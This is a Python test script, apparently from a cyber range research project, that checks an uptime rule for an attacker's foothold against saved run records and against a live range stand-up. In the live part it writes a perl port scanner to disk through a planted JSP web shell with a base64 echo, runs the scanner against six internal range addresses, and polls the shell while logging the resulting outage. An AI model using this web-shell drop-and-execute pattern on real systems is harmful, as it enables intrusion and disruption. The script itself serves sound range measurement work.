"""PLAN rev 7, decision 3: the three-quarters up-time rule, a case that should pass and a case that should fail.
Saved records (no supervisor records; up-time from the ordinary jobs on the entry machine): run 1 and the second strict
check (item 5) must FAIL, the rehearsal must PASS. Live free stand-up (start foothold, the updated supervisor): run 1's
scanner through the planted shell causes a real outage; the end-state record's supervisor events give the down
minutes over a 60-minute window from the stand-up, which must PASS (about 7 minutes down). Writes uptime_proof.json.
Usage (range up with start=foothold): .venv/bin/python <this>"""
import json
import os
import subprocess
import sys
import time
import urllib.parse

sys.path.insert(0, "scripts")
import live_arms_race_run as L  # noqa: E402
import outside_record_check as o  # noqa: E402

HERE = os.path.dirname(os.path.abspath(__file__))
out = {}
RUNS = {"run1": "docs/runs/2026-12-20-claim2-series/claim2_B_1_seed1337_1797805278/claim2_B_1_seed1337_1797805278.jsonl",
        "item5": "docs/runs/2026-12-19-item5-strict/artex_item5_strict_seed1337_1797744824/"
                 "artex_item5_strict_seed1337_1797744824.jsonl",
        "rehearsal": "docs/runs/2026-12-19-rehearsal/artex_rehearsal_seed1337_1797711053/"
                     "artex_rehearsal_seed1337_1797711053.jsonl"}
for name, chain in RUNS.items():
    ev = [json.loads(ln) for ln in open(chain)]
    mk = {e["data"]["marker"]: e["data"].get("ts", e["ts"]) for e in ev if e["action"] == "episode.marker"}
    entry = next((e["data"].get("entry") for e in ev if e["action"] == "floor.boundary"), None)
    jobs = [e for e in ev if e["action"] == "benign.activity"]
    by = o.ordinary_jobs_by_machine(jobs, mk["ATTACKER_UP"])
    lost = o.foothold_lost_finding(by, entry, None, up=mk["ATTACKER_UP"])
    out[name] = o.foothold_uptime(entry, None, lost, mk["ATTACKER_UP"], mk["DEADLINE"])
    out[name]["no_result_reason"] = o.pilot_no_result({"result": {"check_ok": True}, "numbers": {
        "foothold_uptime": out[name], "first_forwarded_to_target_s_after_start": 1}})["why"]

# the live stand-up
started = subprocess.run(["sg", "docker", "-c", "docker inspect range-portal --format '{{.State.StartedAt}}'"],
                         capture_output=True, text=True).stdout.strip()
import datetime  # noqa: E402
t0 = datetime.datetime.fromisoformat(started[:26].rstrip("Z") + "+00:00").timestamp()
cmd = urllib.parse.quote("perl /tmp/s.pl 10.80.102.185,10.80.115.18,10.80.181.46,10.80.190.13,10.80.200.28,"
                         "10.80.202.39 1-10000 1 500 2>&1 | tail -1")
scanner = open(os.path.join(HERE, "attacker-scanner-from-run1.pl"), "rb").read()
import base64  # noqa: E402
drop = urllib.parse.quote(f"echo '{base64.b64encode(scanner).decode()}' | base64 -d > /tmp/s.pl; echo dropped")
subprocess.run(["sg", "docker", "-c", f"docker exec range-attacker wget -qO- -T 20 "
                f"'http://10.80.169.22:8080/includes/status.jsp?cmd={drop}'"], capture_output=True, text=True)
p = subprocess.Popen(["sg", "docker", "-c", f"docker exec range-attacker wget -qO- -T 900 "
                      f"'http://10.80.169.22:8080/includes/status.jsp?cmd={cmd}'"],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
# the attacker's view: poll the shell from its segment every 2 s until it has answered for 60 s straight after an
# outage and the scanner is gone (at most 20 minutes) -- the ground truth the record's down minutes are compared with
polls, tp = [], time.time()
while time.time() - tp < 1200:
    r = subprocess.run(["sg", "docker", "-c", "docker exec range-attacker wget -qO- -T 3 "
                        "'http://10.80.169.22:8080/includes/status.jsp?cmd=echo+back-again'"],
                       capture_output=True, text=True)
    polls.append((time.time(), "back-again" in r.stdout))
    bad = [t for t, ok in polls if not ok]
    if bad and polls[-1][0] - bad[-1] >= 60:
        n = subprocess.run(["sg", "docker", "-c", "docker exec range-portal sh -c 'pgrep -c perl || true'"],
                           capture_output=True, text=True).stdout.strip()
        if n in ("0", ""):
            break
    time.sleep(2)
bad = [t for t, ok in polls if not ok]
observed_down = None
if bad:                                   # the shell's outage as the attacker saw it: first to last failed poll
    observed_down = round((bad[-1] - bad[0]) / 60, 1)
fake = os.path.join(HERE, ".fakelog.jsonl")
with open(fake, "w") as f:
    f.write(json.dumps({"ts": t0}) + "\n")
m = L.machines_at_end(fake)
m.pop("_kernel_text", None)
os.remove(fake)
st = m["machines"]["range-portal"]
out["live_standup"] = o.foothold_uptime("portal", m, None, t0, t0 + 3600)
out["live_standup"]["supervisor_events"] = st.get("supervisor_events")
out["live_standup"]["note"] = "60-minute window from the portal's start (a stand-in for ATTACKER_UP); free stand-up"
out["live_standup"]["attacker_view_down_minutes"] = observed_down
out["live_standup"]["attacker_view_failed_polls"] = len(bad)
out["live_standup"]["attacker_view_first_last_failure_ts"] = [bad[0], bad[-1]] if bad else None
out["checks"] = {"run1_fails": out["run1"]["counts"] is False, "item5_fails": out["item5"]["counts"] is False,
                 "rehearsal_passes": out["rehearsal"]["counts"] is True,
                 "live_outage_passes": out["live_standup"]["counts"] is True and out["live_standup"]["down_minutes"] > 1,
                 # the record's down minutes agree with what the attacker saw, within a minute
                 "record_matches_attacker_view": observed_down is not None
                 and abs(out["live_standup"]["down_minutes"] - observed_down) <= 1.0}
out["all_ok"] = all(out["checks"].values())
json.dump(out, open(os.path.join(HERE, "uptime_proof.json"), "w"), indent=1, default=str)
print(json.dumps(out["checks"], indent=1))
for k in ("run1", "item5", "rehearsal", "live_standup"):
    print(k, {x: out[k][x] for x in ("window_minutes", "down_minutes", "up_fraction", "counts", "outages")})
